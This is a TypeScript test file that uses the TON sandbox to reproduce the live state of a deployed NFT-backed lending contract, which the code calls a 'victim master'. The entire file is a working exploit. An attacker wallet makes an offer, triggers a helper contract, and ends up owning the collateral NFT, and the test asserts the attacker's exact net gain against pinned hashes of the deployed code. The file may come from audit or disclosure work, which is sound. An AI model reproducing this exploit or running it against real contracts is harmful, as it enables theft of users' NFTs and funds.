import { Blockchain, SandboxContract, TreasuryContract } from '@ton/sandbox';
import { Address, Cell, Dictionary, beginCell, contractAddress, toNano } from '@ton/core';
import { Master } from '../wrappers/Master';
import { Helper } from '../wrappers/Helper';
import { NFTCollection } from '../wrappers/NFTCollection';
import { NFTItem } from '../wrappers/NFTItem';
import '@ton/test-utils';
import { compile } from '@ton/blueprint';
import { deployedMasterCode, deployedHelperCode } from './ooia_deployed_codes';

const TON_KEY = Address.parse('UQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAJKZ');
const LIVE_BALANCE = 147380764n;
const LIVE_AMOUNT = toNano('10');
const LIVE_APR = toNano('2');
const LIVE_DURATION = 86400n;
const LIVE_NFT_FEE = toNano('0.03');
const LIVE_PLATFORM_FEE = 100000000n; // 0.1 TON per getter

function masterData(cfg: {
  owner: Address; nft: Address; jettonWallet: Address; active: bigint; offerAccept: bigint;
  offers: Dictionary<Address, bigint>; amount: bigint; loanDuration: bigint; aprAmount: bigint;
  helperCode: Cell; platform: Address; nftFee: bigint; platformFee: bigint; currentHelperId: bigint;
}) {
  return beginCell()
    .storeAddress(cfg.owner)
    .storeAddress(cfg.nft)
    .storeAddress(cfg.jettonWallet)
    .storeUint(cfg.active, 1)
    .storeUint(cfg.offerAccept, 1)
    .storeDict(cfg.offers)
    .storeRef(beginCell()
      .storeCoins(cfg.amount)
      .storeUint(cfg.loanDuration, 64)
      .storeCoins(cfg.aprAmount)
      .storeRef(cfg.helperCode)
      .storeAddress(cfg.platform)
      .storeCoins(cfg.nftFee)
      .storeUint(cfg.platformFee, 64)
      .storeUint(cfg.currentHelperId, 64)
      .endCell())
    .endCell();
}

describe('OOIA live-state reproduction (victim master 0x1ba0..., 147380764 lamports, nftFee 0.03, platformFee 0.1)', () => {
  let blockchain: Blockchain;
  let users: SandboxContract<TreasuryContract>[];
  let master: SandboxContract<Master>;
  let item: SandboxContract<NFTItem>;
  let codeNFTCollection: Cell;
  let codeNFTItem: Cell;

  beforeAll(async () => {
    codeNFTCollection = await compile('NFTCollection');
    codeNFTItem = await compile('NFTItem');
  });

  beforeEach(async () => {
    blockchain = await Blockchain.create();
    blockchain.now = 1798597743; // 2026-12-30T02:29:03Z fresh pin
    users = await blockchain.createWallets(5);
    const collection = blockchain.openContract(NFTCollection.createFromConfig({
      owner: users[0].address, collectionContent: Cell.EMPTY, commonContent: Cell.EMPTY,
      itemCode: codeNFTItem, royaltyBase: 100n, royaltyFactor: 100n,
    }, codeNFTCollection));
    await collection.sendDeploy(users[0].getSender(), toNano('0.05'));
    const minted = (await collection.sendMint(users[0].getSender(), toNano('1'), 0)).result;
    item = blockchain.openContract(minted);
    // master with deployed code, active=1, open offer (offer_accept=0), helper id 0
    const data = masterData({
      owner: users[0].address, nft: item.address, jettonWallet: TON_KEY,
      active: 1n, offerAccept: 0n, offers: Dictionary.empty(Dictionary.Keys.Address()),
      amount: LIVE_AMOUNT, loanDuration: LIVE_DURATION, aprAmount: LIVE_APR,
      helperCode: deployedHelperCode, platform: users[4].address, nftFee: LIVE_NFT_FEE,
      platformFee: LIVE_PLATFORM_FEE, currentHelperId: 0n,
    });
    const init = { code: deployedMasterCode, data };
    const addr = contractAddress(0, init);
    master = blockchain.openContract(new Master(addr, init));
    await master.sendDeploy(users[0].getSender(), toNano('0.06'));
    // transfer NFT to master
    await item.sendTransfer(users[0].getSender(), toNano('0.1'), master.address, undefined, toNano('0.02'));
    console.log('owner after transfer', (await item.getOwner()).toString(), 'master', master.address.toString());
    // top up master to exact live balance 147,380,764 lamports
    const cur = (await blockchain.getContract(master.address)).balance;
    console.log('master balance after deploy+nft transfer', cur.toString(), 'target', LIVE_BALANCE.toString());
    if (cur < LIVE_BALANCE) {
      await users[2].send({ to: master.address, value: LIVE_BALANCE - cur + 277200n, body: Cell.EMPTY, sendMode: 1 });
    }
    console.log('master balance final pre', (await blockchain.getContract(master.address)).balance.toString());
  });

  it('attacker steals NFT and measures exact net sandbox gain', async () => {
    expect(deployedMasterCode.hash().toString('base64')).toEqual('xBf368R5dVA0Tp+M0Zerf90k3R1nbz5Oq89w4PwdHf4=');
    expect(deployedHelperCode.hash().toString('base64')).toEqual('Xg1bxARZLYHZFcJ5T20VRid4rFi+iyFRnNC8xtlXP3s=');
    const attacker = users[1];
    const attackerAddr = attacker.address;
    const balBefore = (await blockchain.getContract(attackerAddr)).balance;
    const masterBefore = (await blockchain.getContract(master.address)).balance;
    await master.sendMakeOffer(attacker.getSender(), toNano('10.2'), {
      queryId: 1n, owner: attackerAddr, offerAmount: LIVE_AMOUNT, aprAmount: LIVE_APR, loanDuration: LIVE_DURATION,
    });
    const helper = blockchain.openContract(await master.getHelper(TON_KEY, attackerAddr, 0n));
    await helper.sendCheck();
    const nftOwnerAfter = await item.getOwner();
    const balAfter = (await blockchain.getContract(attackerAddr)).balance;
    const masterAfter = (await blockchain.getContract(master.address)).balance;
    const helperAfter = (await blockchain.getContract(helper.address)).balance;
    const delta = balAfter - balBefore;
    console.log('nft owner after', nftOwnerAfter.toString(), 'equals attacker?', nftOwnerAfter.equals(attackerAddr));
    console.log('attacker balance delta lamports', delta.toString(), 'TON', Number(delta)/1e9);
    console.log('master before/after', masterBefore.toString(), masterAfter.toString());
    console.log('helper after', helperAfter.toString());
    expect(masterBefore).toBe(LIVE_BALANCE);
    expect(nftOwnerAfter.equals(attackerAddr)).toBe(true);
    expect(delta).toBe(66382364n);
  });
});
